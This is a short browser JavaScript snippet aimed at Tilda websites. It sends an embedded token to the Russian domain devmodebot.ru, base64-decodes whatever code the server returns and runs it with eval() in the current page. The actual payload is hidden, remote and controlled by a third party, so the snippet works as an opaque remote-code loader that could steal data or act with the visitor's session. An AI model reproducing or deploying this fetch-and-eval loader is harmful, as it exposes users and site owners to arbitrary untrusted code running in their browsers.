(function() {
  const token = "l_SpKwzFOrBoePpi6zWTyLTo5z0CFdkyNydFYoHWD8uBgDAeGsBOxVCC4BfSSjpsz5YtdUloxYNIKpg8kOUpHToogKkdI5n5p9Nv0b71ERVAmwwF4W2JB_hqcdQZN3WMVL8amJXh4uoI7EUvSKG1TaX3J5bhGsxsSlAW2aCX_TnAxJ2tdHhVdq9N4-zWpx3Af7WiIHJh";
  const hostname = window.location.hostname;

  if (!hostname.includes("tilda")) {
    console.warn("This script is for Tilda sites. You are on:", hostname);
    alert("Script works only on Tilda sites.");
    return;
  }

  fetch("https://devmodebot.ru/copy", {
    method: "POST",
    headers: {
      "Content-Type": "application/json"
    },
    body: JSON.stringify({ token })
  })
  .then(res => {
    if (!res.ok) {
      throw new Error(`Error ${res.status}: ${res.statusText}`);
    }
    return res.json();
  })
  .then(data => {
    if (data.output) {
      try {
        const decoded = decodeURIComponent(escape(window.atob(data.output)));
        eval(decoded);
      } catch (e) {
        console.error("Error executing code from output:", e);
      }
    } else {
      console.error("No 'output' field in server response");
    }
  })
  .catch(err => {
    console.error("Error requesting server:", err);
  });
})();